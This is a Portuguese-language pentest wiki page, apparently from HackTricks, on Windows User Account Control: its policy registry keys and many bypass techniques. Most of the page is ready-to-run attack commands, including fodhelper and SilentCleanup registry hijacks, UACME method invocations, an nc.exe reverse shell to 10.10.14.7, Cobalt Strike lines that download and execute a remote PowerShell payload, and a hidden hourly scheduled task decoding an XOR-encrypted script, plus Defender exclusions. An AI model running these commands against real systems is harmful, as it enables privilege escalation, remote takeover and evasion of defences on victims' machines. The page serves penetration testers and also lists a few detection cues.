# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Controle de Conta de Usuário

{{#include ../../banners/hacktricks-training.md}}

## UAC

[Controle de Conta de Usuário (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) é um recurso que permite **uma solicitação de consentimento para atividades com privilégios elevados**. Os aplicativos têm diferentes níveis de `integrity`, e um programa com um **nível alto** pode executar tarefas que **podem comprometer o sistema**. Quando o UAC está habilitado, os aplicativos e as tarefas sempre **são executados no contexto de segurança de uma conta não administrativa** , a menos que um administrador autorize explicitamente que esses aplicativos/tarefas tenham acesso de nível de administrador ao sistema para serem executados. É um recurso de conveniência que protege os administradores contra alterações não intencionais, mas não é considerado um limite de segurança.<sup>[[2]](#references)</sup>

Para saber mais sobre níveis de integridade:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

Quando o UAC está em vigor, um usuário administrador recebe 2 tokens: um token de usuário padrão, para executar ações comuns com integridade média, e outro com privilégios de administrador.

Esta [página](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) explica detalhadamente como o UAC funciona e inclui o processo de logon, a experiência do usuário, e a arquitetura do UAC.<sup>[[2]](#references)</sup> Os administradores podem usar políticas de segurança para configurar o funcionamento do UAC especificamente para sua organização no nível local (usando secpol.msc), ou configuradas e distribuídas por meio de Objetos de Política de Grupo (GPO) em um ambiente de domínio do Active Directory. As várias configurações são discutidas em detalhes [aqui](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings). Há 10 configurações de Política de Grupo que podem ser definidas para o UAC. A tabela a seguir fornece mais detalhes:

| Configuração da Política de Grupo                                                                                                                                                                                                                                                                                                                                                           | Chave do Registro                | Configuração padrão                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [Controle de Conta de Usuário: Modo de Aprovação de Administrador para a conta interna de Administrador](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (Desabilitado)                                             |
| [Controle de Conta de Usuário: Comportamento da solicitação de elevação para administradores no Modo de Aprovação de Administrador](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (Solicitar consentimento para binários que não sejam do Windows na área de trabalho segura) |
| [Controle de Conta de Usuário: Comportamento da solicitação de elevação para usuários padrão](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (Solicitar credenciais na área de trabalho segura)         |
| [Controle de Conta de Usuário: Detectar instalações de aplicativos e solicitar elevação](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (Habilitado; desabilitado por padrão na edição Enterprise)           |
| [Controle de Conta de Usuário: elevar somente executáveis assinados e validados](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (Desativado)                                             |
| [Controle de Conta de Usuário: elevar somente aplicativos UIAccess instalados em locais seguros](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (Ativado)                                              |
| [Controle de Conta de Usuário: executar todos os administradores no Modo de Aprovação de Administrador](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (Ativado)                                              |
| [Controle de Conta de Usuário: permitir que aplicativos UIAccess solicitem elevação sem usar a área de trabalho segura](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (Desativado)                                             |
| [Controle de Conta de Usuário: alternar para a área de trabalho segura ao solicitar elevação](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (Ativado)                                              |
| [Controle de Conta de Usuário: virtualizar falhas de gravação em arquivos e no registro para locais por usuário](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (Ativado)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Políticas para instalação de software no Windows

As **políticas de segurança locais** ("secpol.msc" na maioria dos sistemas) são configuradas por padrão para **impedir que usuários sem privilégios de administrador instalem software**. Isso significa que, mesmo que um usuário sem privilégios de administrador consiga baixar o instalador do seu software, não poderá executá-lo sem uma conta de administrador.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>Chaves do Registro para forçar o UAC a solicitar elevação

Como usuário padrão sem privilégios de administrador, você pode garantir que a conta "padrão" **seja solicitada a fornecer credenciais pelo UAC** ao tentar realizar determinadas ações. Essa ação exigiria a modificação de determinadas **chaves do Registro**, para as quais são necessárias permissões de administrador, a menos que haja um **desvio do UAC** ou o invasor já esteja conectado como administrador.

Mesmo que o usuário pertença ao grupo **Administradores** , essas alterações forçam o usuário a **inserir novamente as credenciais da conta** para realizar ações administrativas.

**Na prática, isso só é útil quando você já tem um token elevado, um desvio do UAC ou uma configuração incorreta que permite alterar essas chaves; caso contrário, a gravação no Registro será bloqueada.**

As chaves e entradas do Registro que você deve alterar são as seguintes (com seus valores padrão entre parênteses):

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

Isso também pode ser feito manualmente pela ferramenta Política de Segurança Local. Depois de alteradas, as operações administrativas solicitam que o usuário insira novamente suas credenciais.

### <span class="translation-source-anchor" id="note"></span>Observação

**O Controle de Conta de Usuário não é uma barreira de segurança.** Portanto, usuários padrão não podem escapar de suas contas e obter privilégios de administrador sem uma exploração de escalonamento de privilégios local.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>Solicitar a um usuário "acesso total ao computador"

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>Privilégios do UAC

- O Modo Protegido do Internet Explorer usa verificações de integridade para impedir que processos com nível de integridade alto (como navegadores da Web) acessem dados com nível de integridade baixo (como os arquivos temporários da Internet). Isso é feito executando o navegador com um token de baixa integridade. Quando o navegador tenta acessar dados armazenados na zona de baixa integridade, o sistema operacional verifica o nível de integridade do processo e permite o acesso conforme apropriado. Esse recurso ajuda a impedir que ataques de execução remota de código obtenham acesso a dados confidenciais do sistema.
- Quando um usuário faz logon no Windows, o sistema cria um token de acesso que contém uma lista dos privilégios do usuário. Os privilégios são definidos como a combinação dos direitos e recursos de um usuário. O token também contém uma lista das credenciais do usuário, usadas para autenticá-lo no computador e nos recursos da rede.

### <span class="translation-source-anchor" id="autoadminlogon"></span>Logon automático de administrador

Para configurar o Windows para fazer logon automaticamente de um usuário específico na inicialização, defina a **chave do Registro `AutoAdminLogon`**. Isso é útil em ambientes de quiosque ou para fins de teste. Use esse recurso somente em sistemas seguros, pois a senha fica exposta no Registro.

Defina as seguintes chaves usando o Editor do Registro ou `reg add`:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = nome de usuário
  - `DefaultPassword` = senha

Para voltar ao comportamento normal de logon, defina `AutoAdminLogon` como 0.

## <span class="translation-source-anchor" id="uac-bypass"></span>Contorno do UAC

> [!TIP]
> Observe que, se você tiver acesso gráfico à máquina vítima, contornar o UAC é simples: basta clicar em "Sim" quando o prompt do UAC aparecer

O contorno do UAC é necessário na seguinte situação: **o UAC está ativado, seu processo está sendo executado em um contexto de integridade média e seu usuário pertence ao grupo de administradores**.

É importante mencionar que é **muito mais difícil contornar o UAC quando ele está no nível de segurança mais alto (Sempre notificar) do que em qualquer um dos outros níveis (Padrão).**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>Triagem rápida a partir de um shell de integridade média

Antes de tentar contornar a proteção, confirme se este é o cenário correto e compare a compilação do host com métodos comprovadamente funcionais:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Observações práticas:
- Se `EnableLUA=0`, não é necessário contornar a proteção: qualquer token de administrador pode solicitar diretamente alta integridade.
- `ConsentPromptBehaviorAdmin=2` ou `5` é o cenário comum para contornos com elevação automática ou baseados em COM.
- `Always Notify` eleva o nível de dificuldade, mas você ainda deve testar a compilação exata em vez de presumir que não funcionará: o UACME ainda acompanha alguns métodos `AlwaysNotify compatible` em compilações modernas do Windows.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC desativado

Se o UAC já estiver desativado (`ConsentPromptBehaviorAdmin` é **`0`**), você pode **executar um shell reverso com privilégios de administrador** (nível de integridade alto) usando algo como:

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>Contorno do UAC com duplicação de token

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>RPC local + objeto de depuração reutilizável

A interface RPC local do AppInfo `201ef99a-7fa0-444c-9399-19ba84f12a1a` pode criar um processo com a depuração habilitada. Processos criados por depuração na mesma thread compartilham o objeto de depuração da thread; um evento de depuração de criação contém um identificador de processo com acesso total, mesmo quando o próprio resultado RPC concede apenas acesso limitado. Isso transforma a reutilização do objeto de depuração em uma primitiva de UAC para um membro do grupo Administradores com integridade média.<sup>[[11]](#references)[[12]](#references)</sup>

Uma cadeia prática é:<sup>[[11]](#references)[[12]](#references)</sup>

1. Chame o método RPC local (diretamente ou por meio de `NdrAsyncClientCall`) para criar um processo sacrificial não elevado com a depuração habilitada.
2. Consulte `ProcessDebugObjectHandle` com `NtQueryInformationProcess`, desconecte-o com `NtRemoveProcessDebug`, mantenha o objeto e encerre o processo sacrificial.
3. Use a mesma interface RPC para criar um processo confiável com elevação automática e, em seguida, associe o objeto salvo à thread chamadora por meio de `DbgUiSetThreadDebugObject`.
4. Chame `WaitForDebugEvent` e obtenha o identificador de processo do evento `CREATE_PROCESS_DEBUG_EVENT`; duplique-o com `NtDuplicateObject` antes de continuar.
5. Forneça o identificador duplicado a `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` e inicie a carga útil com uma estrutura estendida de informações de inicialização. Isso reutiliza o contexto do processo elevado e também dá ao processo filho uma relação com um processo pai aparentemente confiável.

Procure a sequência curta, não apenas o binário com elevação automática: criação de processo por RPC local do AppInfo, consultas a `ProcessDebugObjectHandle`, desanexação/reativação do depurador, evento de criação de depuração imediato, duplicação de identificador, e um processo filho cujo processo pai registrado não corresponde ao processo que executou as APIs de criação.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>Contorno de UAC **muito** básico (acesso total ao sistema de arquivos)

Se você tiver um shell com um usuário que pertence ao grupo Administradores, poderá **montar o compartilhamento C$** via SMB (sistema de arquivos) localmente em um novo disco e terá **acesso a tudo no sistema de arquivos** (até mesmo à pasta pessoal do Administrador).

> [!WARNING]
> **Parece que este truque não funciona mais**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Contorno do UAC com Cobalt Strike

As técnicas do Cobalt Strike só funcionarão se o UAC não estiver configurado no nível máximo de segurança

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** e **Metasploit** também têm vários módulos para **contornar** o **UAC**.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>Interfaces COM elevadas (`ICMLuaUtil` / `CMSTPLUA`)

Objetos COM com elevação automática continuam sendo uma superfície prática de UAC nas versões modernas. O `ICMLuaUtil` ainda é listado pelo UACME como funcional nas versões atuais do Windows, e as ferramentas ofensivas continuam adaptando o `CMSTPLUA` ao combinar um processo de área de trabalho interativa, execução de 64 bits e, às vezes, falsificação de PEB/processo antes de invocar o Moniker de Elevação COM.<sup>[[3]](#references)</sup>

Dicas práticas:
- Prefira um processo **de 64 bits** na **sessão interativa** do usuário (geralmente `explorer.exe` ou um processo filho dele).
- Se um shell bruto falhar, tente novamente usando uma implementação BOF / UACME em vez de um wrapper ingênuo de `CreateProcess`.
- Espere que a execução do processo filho ocorra em um **processo elevado separado**; muitos BOFs não elevam o beacon atual no próprio processo.

### <span class="translation-source-anchor" id="krbuacbypass"></span>Desvio de KRBUAC

Documentação e ferramenta em [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>Explorações para contornar o UAC

[**UACME**](https://github.com/hfiref0x/UACME) é uma coleção de técnicas para contornar o UAC. Compile-o com Visual Studio ou MSBuild; a compilação cria vários executáveis (por exemplo, `Source\Akagi\output\x64\Debug\Akagi.exe`), então selecione o método adequado à compilação de destino.<sup>[[3]](#references)</sup>\
Tenha cuidado: alguns métodos de contorno iniciam programas visíveis ou exibem avisos que podem alertar o usuário.<sup>[[3]](#references)</sup>

O UACME informa a **versão da compilação a partir da qual cada técnica começou a funcionar**.<sup>[[3]](#references)</sup> Você pode pesquisar uma técnica que afete suas versões:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

Além disso, usando [esta](https://en.wikipedia.org/wiki/Windows_10_version_history) página, você obtém a versão do Windows `1607` a partir dos números de compilação.

Um fluxo de trabalho prático é primeiro **identificar a compilação do host** e só então executar o método correspondente:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- O `WinPwnage` compara rapidamente a compilação local com seus métodos de UAC conhecidos, o que é útil para descartar PoCs inoperantes rapidamente.<sup>[[4]](#references)</sup>
- O `UACME` continua sendo o melhor catálogo público para associar um método de contorno a uma compilação específica. A versão 3.7.1 adicionou os métodos 83–85, enquanto a versão anterior voltou a testar os métodos existentes no **Windows 11 25H2**; consulte novamente a tabela de métodos e as notas da versão, em vez de presumir que uma PoC antiga ainda se aplica sem alterações.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>Cadeias WNF/UIAccess compatíveis com Always Notify (UACME 3.7.1)

O `Always Notify` não elimina todos os métodos para contornar o UAC. O UACME 3.7.1 implementa três novos métodos x64 que combinam estado de ambiente/protocolo controlado pelo usuário com o comportamento de tarefas agendadas elevadas ou UIAccess, e marca todos como compatíveis com `AlwaysNotify compatible`:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** redirecione `SystemRoot` para que o `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` acionado pelo WNF faça o `taskhostw.exe` elevado carregar lateralmente `unifiedconsent.dll`. O UACME rastreia esse método desde a compilação 19041 do Windows 10.
- **84 — TabTip:** use a mesma primitiva de variável de ambiente contra o `TabTip.exe` com UIAccess, que carrega `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` ou `rsaenh.dll`, dependendo da compilação; em seguida, faça a transição a partir do contexto UIAccess resultante, de alta integridade. O UACME rastreia esse método desde o Windows 8.1 / Server 2016.
- **85 — Narrator:** sequestre o protocolo `feedback-hub` por usuário, controle o Narrator com `Alt+CapsLock+F` e, em seguida, inicie uma cópia gravável do `osk.exe` que carregue lateralmente `OskSupport.dll`. Isso exige uma área de trabalho interativa e é rastreado desde o Windows 10 1809 / Server 2019.

Depois de compilar as unidades de payload e o Akagi conforme documentado pelo UACME, invoque o número do método correspondente (o comando opcional é `cmd.exe` por padrão):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

Os métodos 84 e 85 dependem de UIAccess/interação com a área de trabalho; portanto, não espere que funcionem sem alterações a partir da Sessão 0 ou de um shell de serviço não interativo. Os três manipulam o estado de ambiente/protocolo e preparam DLLs; inspecione a implementação e remova esses artefatos após os testes.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Substituição do carregador WebView2 do Quick Assist (Sempre notificar)

No UAC clássico, o `QuickAssist.exe` assinado com UIAccess pode iniciar sem um aviso de consentimento, mesmo com **Sempre notificar**. Seu carregador WebView2 aceita a substituição `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder` por usuário, com um valor de cadeia de caracteres `QuickAssist.exe` que aponta para a pasta escolhida. Se essa pasta contiver uma DLL maliciosa em `EBWebView\x64\EmbeddedBrowserWebView.dll` (ou `x86` para uma compilação de 32 bits), a DLL será carregada dentro do processo UIAccess de alta integridade. Isso **ainda não é um token de administrador**: para obter privilégios de administrador, migre para um processo existente de alta integridade com uma janela na mesma área de trabalho ou inicie uma tarefa elevada acessível que crie um, usando o [fluxo de trabalho de gancho de janela/identificador de processo do UIAccess](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape).<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

O PoC original inclui a DLL WebView2 e o recurso de versão, grava a substituição temporária, inicia `ms-quick-assist:` e remove os artefatos depois. Compile o PoC e a DLL de exemplo e teste em uma sessão interativa de cliente com o Quick Assist e o WebView2 instalados; o método **81** do UACME é outra implementação. Não presuma que isso funcione nas compilações atuais de **Proteção de Administrador** : a Microsoft alterou as inicializações do UIAccess para usar um token de administrador sombra filtrado, removendo o requisito prévio de um perfil de usuário compartilhado para essa substituição do carregador.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>Desvio do UAC – fodhelper.exe (sequestro do Registro)

O binário confiável `fodhelper.exe` é elevado automaticamente nas versões modernas do Windows. Ao ser iniciado, ele consulta o caminho do Registro por usuário abaixo sem validar o verbo `DelegateExecute`. Inserir um comando nesse local permite que um processo de integridade média (com o usuário pertencente ao grupo Administradores) inicie um processo de alta integridade sem um aviso do UAC.

Caminho do Registro consultado por fodhelper:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>Etapas do PowerShell (defina sua carga útil e, em seguida, acione)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- Funciona quando o usuário atual é membro do grupo Administradores e o nível do UAC está no padrão/mais permissivo (não em Sempre notificar com restrições adicionais).
- Use o caminho `sysnative` para iniciar um PowerShell de 64 bits a partir de um processo de 32 bits no Windows de 64 bits.
- A carga útil pode ser qualquer comando (PowerShell, cmd ou o caminho de um EXE). Para manter a discrição, evite interfaces que solicitem interação.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>Acionamento de `ComputerDefaults.exe` para o mesmo manipulador `ms-settings`

O `ComputerDefaults.exe` resolve a mesma associação `ms-settings\Shell\Open\command` por usuário que o `fodhelper.exe`.<sup>[[13]](#references)[[14]](#references)</sup> Depois de definir o comando padrão e o valor vazio de `DelegateExecute` acima, use `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` como acionamento alternativo; não repita a configuração do Registro.<sup>[[13]](#references)[[14]](#references)</sup> Os pré-requisitos de administrador com integridade média e da política do UAC descritos acima nas notas sobre `fodhelper.exe` continuam aplicáveis.<sup>[[2]](#references)[[3]](#references)</sup> O UACME cataloga esse acionamento a partir do Windows 10 RS4 (build 17134); portanto, verifique-o na compilação de destino.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>Variante de sequestro de CurVer/extensão (somente HKCU)

Amostras recentes que abusam do `fodhelper.exe` evitam `DelegateExecute` e, em vez disso, **redirecionam o ProgID `ms-settings`** por meio do valor `CurVer` por usuário. O binário com elevação automática ainda resolve o manipulador em `HKCU`, portanto, não é necessário um token de administrador para inserir as chaves:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

Uma vez elevado, o malware geralmente **desativa solicitações futuras** definindo `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` como `0`, e então realiza outras ações para evadir as defesas (por exemplo, `Add-MpPreference -ExclusionPath C:\ProgramData`) e recria a persistência para ser executado com alta integridade. Uma tarefa de persistência típica armazena em disco um **script do PowerShell criptografado com XOR** e o decodifica/executa na memória a cada hora:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

Esta variante ainda remove o dropper e deixa apenas os payloads preparados, fazendo com que a detecção dependa do monitoramento do **sequestro de `CurVer`**, da adulteração de `ConsentPromptBehaviorAdmin`, da criação de exclusões do Defender ou de tarefas agendadas que descriptografam o PowerShell na memória.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>Contorno do UAC por meio da tarefa `SilentCleanup` (`HKCU\Environment\windir`)

`SilentCleanup` inicia `cleanmgr.exe` com privilégios mais altos e expande `%windir%` a partir do ambiente do usuário. Se você controlar `HKCU\Environment\windir`, poderá redirecionar essa expansão para um comando arbitrário e obter alta integridade sem uma caixa de diálogo de consentimento.<sup>[[8]](#references)</sup> Este método ainda vale a pena ser testado em versões recentes porque o UACME mantém a técnica ativa e o acompanhamento recente de problemas indica que o Windows 11 24H2 pode exigir apenas pequenos ajustes nas aspas.<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

Se a tarefa colocar o caminho entre aspas nessa versão, tente novamente com o payload terminando em uma aspa (por exemplo, `cmd.exe"`). Sempre limpe `HKCU\Environment\windir` após os testes.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>Mais formas de contornar o UAC

Muitos métodos clássicos de contorno do UAC que exploram fluxos de interface, objetos COM ou interação com a área de trabalho exigem uma **sessão interativa completa** com a vítima; um shell comum de `nc.exe` ou um serviço em execução na **Sessão 0** muitas vezes não é suficiente.

Muitas vezes, você pode resolver isso usando uma sessão do **meterpreter** . Migre para um **processo** cujo valor de **Sessão** seja igual a **1**:

![Aponte ms-settings para uma extensão personalizada (.thm) e associe essa extensão ao nosso payload - Mais formas de contornar o UAC: Você pode obter isso usando uma sessão do meterpreter. Migre para um processo cujo valor de Sessão...](<../../images/image (863).png>)

(_explorer.exe_ deve funcionar)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>Contorno do UAC com interface gráfica

Se você tiver acesso a uma **interface gráfica, basta aceitar a solicitação do UAC** quando ela aparecer; você não precisa realmente de um método técnico para contorná-lo. Portanto, obter uma sessão com interface gráfica costuma ser suficiente para superar o obstáculo prático imposto pelo UAC.

Além disso, se você obtiver uma sessão com interface gráfica que alguém estava usando (possivelmente por RDP), haverá **algumas ferramentas em execução como administrador** a partir das quais você poderá **executar** , por exemplo, um **cmd** **como administrador** diretamente sem receber outra solicitação do UAC, como [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). Isso pode ser um pouco mais **discreto**.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>Contorno do UAC por força bruta com muito ruído

Se o ruído for aceitável, uma ferramenta como [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) pode solicitar elevação repetidamente até que o usuário a aceite.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>Seu próprio método de contorno — metodologia básica para contornar o UAC

Se você der uma olhada no **UACME** , perceberá que **muitos métodos de contorno do UAC exploram o sequestro de DLL** (geralmente fazendo com que um binário elevado carregue uma DLL controlada pelo invasor a partir de um caminho gravável). [Leia isto para saber como encontrar uma vulnerabilidade de sequestro de DLL](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. Encontre um binário que **se eleve automaticamente** (verifique se, ao ser executado, ele funciona com alto nível de integridade).
2. Com o procmon, encontre eventos "**NAME NOT FOUND**" que possam ser vulneráveis a **sequestro de DLL**.
